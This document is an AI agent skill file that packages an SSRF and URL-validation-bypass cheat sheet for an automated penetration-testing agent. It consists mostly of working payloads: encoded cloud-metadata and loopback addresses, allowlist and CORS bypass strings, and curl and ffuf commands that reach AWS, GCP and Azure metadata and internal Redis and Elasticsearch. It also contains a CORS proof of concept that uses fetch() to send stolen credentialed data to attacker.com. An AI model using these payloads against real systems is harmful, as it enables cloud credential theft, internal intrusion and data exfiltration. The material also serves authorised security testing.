---
name: ssrf-url-bypass
description: Invoke this skill when a target accepts a URL/host as input and validates it against a blocklist, allowlist, or loopback/metadata filter — cloud metadata endpoint targeting, loopback/localhost encoding variants, domain-allowlist and CORS-origin bypass tricks, IPv6 edge cases, and fake-relative-URL/Unicode-splitting payloads for defeating the validator. Sourced from PortSwigger's SSRF URL-validation-bypass cheat sheet.
trigger: ssrf, url bypass, url validation bypass, open redirect bypass, ssrf bypass, cloud metadata, 169.254.169.254, loopback bypass, domain allowlist bypass, redirect bypass, url filter bypass
---

# SSRF & URL Validation Bypass

**No OOB collaborator is configured in this environment** — same caveat `api-security` carries
for its SSRF phase. These payloads are for getting *past* a URL validator to reach a target you
can then confirm **in-band**: metadata-endpoint content reflected in the response, a
timing/error differential between a valid and invalid internal target, or a redirect that is
itself the proof. Don't spend turns on blind/DNS-rebinding variants expecting a callback to
land anywhere — DNS rebinding specifically also needs a real attacker-controlled authoritative
DNS zone with a short TTL, not a placeholder domain (`*.invalid`, `example.com`, etc., per
RFC 2606, will never resolve to anything useful). Record a blind-SSRF hypothesis as needing
operator-provided OOB infrastructure rather than retrying a callback that cannot work.

## Cloud Metadata Endpoints (169.254.169.254)

Target: `http://<payload>/latest/meta-data/`  
AWS IPv6 native: `http://[FD00:EC2::254]/latest/meta-data/`

| Payload | Technique |
|---------|-----------|
| `169.254.169.254` | Standard |
| `2852039166` | Decimal IP |
| `45801712126` | Decimal with ×10 overflow |
| `0xA9FEA9FE` | Hex IP |
| `0xA9.0xFE.0xA9.0xFE` | Hex octets |
| `0251.0376.0251.0376` | Octal IP |
| `169.254.43518` | 2-byte wide decimal |
| `169.16689662` | 3-byte wide decimal |
| `0xA9.254.0251.0376` | Mixed base |
| `[::FFFF:169.254.169.254]` | IPv4-in-IPv6 bracket |
| `::FFFF:169.254.169.254` | IPv4-in-IPv6 no bracket |
| `[::FFFF:A9FE:A9FE]` | IPv6 hex notation |
| `[0:0:0:0:0:FFFF:A9FE:A9FE]` | Expanded IPv6 |
| `[FD00:EC2::254]` | AWS EC2 native IPv6 |
| `instance-data` | AWS hostname alias |

**Unicode ligature variants (bypass `FF` filter):**
- `[::ﬀﬀ:A9FE:A9FE]` — Latin Small Ligature Ff
- `[0:0:0:0:0:ﬀﬀ:169.254.169.254]`

---

## Loopback / 127.0.0.1 Variants

| Payload | Notes |
|---------|-------|
| `127.0.0.1` | Standard |
| `127.0.0.2` | Also loopback on Linux |
| `127.1` | Short form |
| `127.0.1` | 3-octet |
| `127.000000000000000.1` | Padding zeros |
| `2130706433` | Decimal IP of 127.0.0.1 |
| `45080379393` | Decimal with ×10 overflow |
| `0x7f000001` | Hex |
| `0x7f000002` | 127.0.0.2 hex |
| `0x7F.0x00.0x00.0x01` | Hex octets |
| `0177.0000.0000.0001` | Octal |
| `017700000001` | Octal compact |
| `0.0.0.0` | Binds to all — localhost on many stacks |
| `0000.0000.0000.0000` | Octal 0.0.0.0 |
| `0x00000000` | Hex 0.0.0.0 |
| `0x100000000` | Hex overflow → 0.0.0.0 |
| `0x17f000001` | Hex overflow → 127.0.0.1 |
| `0` | Short zero — curl treats as loopback |
| `0:80` | curl loopback with port |
| `@0` | @0 |
| `localhost` | Hostname |
| `[::1]` | IPv6 loopback |
| `[::]` | IPv6 all-zeros |
| `[::ffff:127.0.0.1]` | IPv4-mapped |
| `[::ffff:7f00:1]` | IPv4-mapped hex |
| `[0:0:0:0:0:ffff:127.0.0.1]` | Expanded IPv4-mapped |
| `[0000::1]` | Compressed |
| `[0000:0000:0000:0000:0000:0000:0000:0001]` | Fully expanded |
| `\l\o\c\a\l\h\o\s\t` | Backslash-escaped |

**Unicode normalization → empty string (browser normalizes to localhost):**
- `­localhost` (U+00AD soft hyphen)
- `͏localhost` (U+034F combining grapheme joiner)
- `᠋localhost` — `᠌localhost` — `᠍localhost` — `᠎localhost` — `᠏localhost` (U+180B–U+180F)
- `​localhost` (U+200B zero-width space)
- `⁠localhost` (U+2060 word joiner)

**Unicode ligatures that normalize to localhost:**
- `localhoﬆ` (U+FB06 Latin Small Ligature St)
- `lo㎈host` (Square Cal)
- `localhoﬅ` (U+FB05 Long St)

**Domain bypass edge cases:**
- `<allowed>.local` / `<allowed>.localhost`
- `localhost.<attacker>` — regex edge case

---

## Domain Allowlist Bypass

When the validator checks that input contains/starts-with/ends-with an allowed domain.

### Credential injection (@ separator)
```
<allowed>@<attacker>
<allowed>:anything@<attacker>
<allowed>:@<attacker>
<allowed>[@<attacker>           # Spring CVE-2024-22243
<allowed>&anything@<attacker>
<allowed>:443\@@<attacker>
<allowed>:443\\@<attacker>
<allowed>:443#\\@<attacker>
```

### Query/fragment confusion
```
<allowed>#<attacker>
<allowed>%23<attacker>          # encoded #
<allowed>?@<attacker>
<allowed>?<attacker>
<attacker>?<allowed>
<attacker>?=<allowed>
<attacker>?=.<allowed>
<attacker>?http://<allowed>
<attacker>#<allowed>
<attacker>#@<allowed>
<attacker>#\\@<allowed>
```

### Path confusion
```
<attacker>/<allowed>
<attacker>//<allowed>
<attacker>///<allowed>
<attacker>/.<allowed>
<attacker>\\.<allowed>
<attacker>\\<allowed>
<attacker>\\anything@<allowed>
<attacker>.<allowed>            # attacker is subdomain of allowed
```

### Prefix/suffix confusion
```
anything<allowed>               # ends-with bypass
s<allowed>                      # starts-with bypass (http://s<allowed>/)
<allowed><attacker>             # no separator
```

### CORS-specific (browser Origin header)
Safari allows these as subdomain separators:
- `<allowed>._.<attacker>` — underscore
- `<allowed>.-.<attacker>` — hyphen
- `<allowed>.,.<attacker>` — comma
- `<allowed>.;.<attacker>` — semicolon
- `<allowed>.!.<attacker>` — exclamation
- `<allowed>.'.<attacker>` — single quote
- `<allowed>.".<attacker>` — double quote
- `<allowed>.(.<attacker>` / `<allowed>.).<attacker>`
- `<allowed>.{.<attacker>` / `<allowed>.}.<attacker>`
- `<allowed>.*.<attacker>` — asterisk
- `<allowed>.&.<attacker>` — ampersand
- `<allowed>.`.<attacker>` — backtick
- `<allowed>.+.<attacker>` (Firefox+Safari)
- `<allowed>.$.<attacker>` (Firefox+Safari)
- `<allowed>.=.<attacker>` — equals
- `<allowed>.~.<attacker>` — tilde

### Whitespace / line separator injection
```
<attacker>\t<allowed>           # tab
<attacker>\n<allowed>           # newline
<attacker>\r\n<allowed>         # CRLF
<attacker>\r<allowed>
<attacker>(U+2028)<allowed>     # line separator
<attacker>(U+2029)<allowed>     # paragraph separator
<attacker> @<allowed>           # space before @
```

### Null byte tricks
```
<attacker>?(U+0000)<allowed>
<attacker>#(U+0000)<allowed>
<attacker>(U+0000)<allowed>
```

### Chained @ confusion
```
127.0.0.1@127.0.0.1@<attacker>
localhost@localhost@<attacker>
[::1]@[::1]@<attacker>
foo@<attacker> @<allowed>
foo@<attacker>:443@<allowed>
<attacker>@@<allowed>
<attacker>&@<allowed>
<attacker>+@<allowed>
<attacker>+&@<allowed>
<attacker>%0d%0a@<allowed>      # CRLF encoded
<attacker>%23@<allowed>         # encoded #
<attacker>%2e@<allowed>         # encoded .
<attacker>%2f@<allowed>         # encoded /
<attacker>%3a443.<allowed>      # encoded :
<attacker>%ff<allowed>          # invalid percent encoding
```

### CORS null origin
- `null` — sandboxed iframe triggers `Origin: null`, trusted by some CORS configs

### Double-dot trailing
- `<attacker>..` — Chrome/Firefox support multiple trailing dots

---

## IPv6 Special Attacks

### Zone ID attack (RFC 6874)
```
[::%<attacker>]
[::%25<attacker>]
```

### IPvFuture (RFC 3986 §3.2.2)
```
[v1.<attacker>]
```

---

## Fake Relative URL Tricks

When app constructs `base + user_input`, these break out:

```
//<attacker>           → protocol-relative
///<attacker>
\/\/<attacker>
/\<attacker>
\\<attacker>
\/<attacker>
@<attacker>
http:@<attacker>
https:@<attacker>
http:<attacker>
https:<attacker>
http:/<attacker>
http:/\<attacker>
http:/\\<attacker>
http:\\<attacker>
http:\<attacker>
http:/0/<attacker>     → 0.0.0.0 loopback
#<attacker>
```

**Control character prefix (browsers strip before parsing):**
- `\t<attacker>` / `\n<attacker>`
- `\r\n//<attacker>` / `\r\n\\<attacker>`
- `(U+0000)http://<attacker>` through `(U+001F)http://<attacker>` — all C0 controls
- `(U+200B)<attacker>` — zero-width space
- `(U+2060)<attacker>` — word joiner
- `(U+00AD)<attacker>` — soft hyphen

**Protocol splitting:**
```
h\tttp://<attacker>
h\nttp://<attacker>
h\rttp://<attacker>
http\t://<attacker>
http\n://<attacker>
http\r://<attacker>
\thttp\t://<attacker>
```

**HTML entity tricks:**
```
/&bsol;/<attacker>     → /\/<attacker>
/&NewLine;/<attacker>
/&sol;/<attacker>
/&Tab;/<attacker>
```

---

## Unicode URL Splitting Characters

These Unicode characters normalize to URL metacharacters in some parsers:

| Unicode | Normalizes to |
|---------|--------------|
| U+FF1A (：) | `:` |
| U+FE55 (﹕) | `:` |
| U+FE13 (︓) | `:` |
| U+2A74 (⩴) | `::` |
| U+FF1F (？) | `?` |
| U+FE56 (﹖) | `?` |
| U+FE16 (︖) | `?` |
| U+2047 (⁇) | `??` |
| U+2048 (⁈) | `?!` |
| U+2049 (⁉) | `!?` |
| U+FF0F (／) | `/` |
| U+2100 (℀) | `a/c` |
| U+2101 (℁) | `a/s` |
| U+2105 (℅) | `c/o` |
| U+2106 (℆) | `c/u` |
| U+FF3C (＼) | `\` |
| U+FE68 (﹨) | `\` |
| U+FF03 (＃) | `#` |
| U+FE5F (﹟) | `#` |
| U+FF20 (＠) | `@` |
| U+FE6B (﹫) | `@` |
| U+FF06 (＆) | `&` |
| U+FE60 (﹠) | `&` |
| U+FF0E (．) | `.` |
| U+FE52 (﹒) | `.` |
| U+2024 (․) | `.` |
| U+2025 (‥) | `..` |
| U+FE30 (︰) | `..` |
| U+2026 (…) | `...` |
| U+FE19 (︙) | `...` |

**Use in domain allowlist bypass:**
- `<attacker>．<allowed>` (U+FF0E) → `<attacker>.<allowed>`
- `<attacker>＆<allowed>` (U+FF06) → `<attacker>&<allowed>`

---

## Exploitation Workflow

### 1. Identify SSRF entry points
```bash
# Look for URL parameters
ffuf -w params.txt -u "https://target.com/fetch?FUZZ=http://169.254.169.254"
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
  -u "https://target.com/api?FUZZ=http://169.254.169.254/latest/meta-data/"
```

### 2. Test cloud metadata access
```bash
# AWS
curl "https://target.com/proxy?url=http://169.254.169.254/latest/meta-data/"
curl "https://target.com/proxy?url=http://2852039166/latest/meta-data/"
curl "https://target.com/proxy?url=http://[::FFFF:A9FE:A9FE]/latest/meta-data/"

# AWS - IMDSv2 (requires PUT first)
curl -X PUT "https://target.com/proxy?url=http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"

# GCP
curl "https://target.com/proxy?url=http://metadata.google.internal/computeMetadata/v1/" \
  -H "Metadata-Flavor: Google"

# Azure
curl "https://target.com/proxy?url=http://169.254.169.254/metadata/instance?api-version=2021-02-01" \
  -H "Metadata: true"
```

### 3. SSRF to internal services
```bash
# Port scan via SSRF (time-based)
for port in 22 80 443 3306 5432 6379 8080 8443 9200 27017; do
  curl -s -o /dev/null -w "%{time_total}" \
    "https://target.com/proxy?url=http://127.0.0.1:$port"
done

# Redis (unauthenticated)
curl "https://target.com/proxy?url=http://127.0.0.1:6379/info"

# Elasticsearch
curl "https://target.com/proxy?url=http://127.0.0.1:9200/_cat/indices"
```

### 4. Open redirect bypass for SSRF
```bash
# If app follows redirects, chain with open redirect on allowed domain
curl "https://target.com/proxy?url=https://allowed.com/redirect?to=http://169.254.169.254/"
```

### 5. Nuclei SSRF templates
```bash
nuclei -u https://target.com -t ssrf/ -t exposures/
nuclei -u https://target.com -t vulnerabilities/generic/ssrf-via-redirect.yaml
```

### 6. DNS rebinding (advanced)
- Register `attacker.com` pointing to `169.254.169.254` via short TTL
- First DNS response: attacker's IP (passes whitelist check)
- Second DNS response: 169.254.169.254 (actual request goes to metadata)

---

## CORS Misconfiguration Testing

```bash
# Test null origin
curl -H "Origin: null" -I https://target.com/api/data

# Test subdomain wildcard
curl -H "Origin: https://evilattacker.com" -I https://target.com/api/data
curl -H "Origin: https://target.com.evil.com" -I https://target.com/api/data

# Test Safari special chars
curl -H "Origin: https://target.com._.evil.com" -I https://target.com/api/data

# CORS PoC
fetch('https://target.com/api/sensitive', {credentials: 'include'})
  .then(r => r.json())
  .then(d => fetch('https://attacker.com/log?d=' + btoa(JSON.stringify(d))))
```

---

## Defense Bypass Notes

- **Blocklist `169.254.169.254`**: Use decimal, hex, octal, IPv6 variants above
- **Blocklist `localhost`**: Use `0`, `0.0.0.0`, `[::1]`, `127.1`, unicode normalizations
- **URL scheme check**: Use `http:/\`, `http:\`, `//`, `\/\/`, or control char prefix
- **endsWith() check**: `attacker.com.<allowed>.com` or `s<allowed>.com`
- **startsWith() check**: `<allowed>.attacker.com`
- **contains() check**: `<allowed>@attacker.com`
- **DNS resolution after parse**: Use DNS rebinding or `localhost.<attacker>`
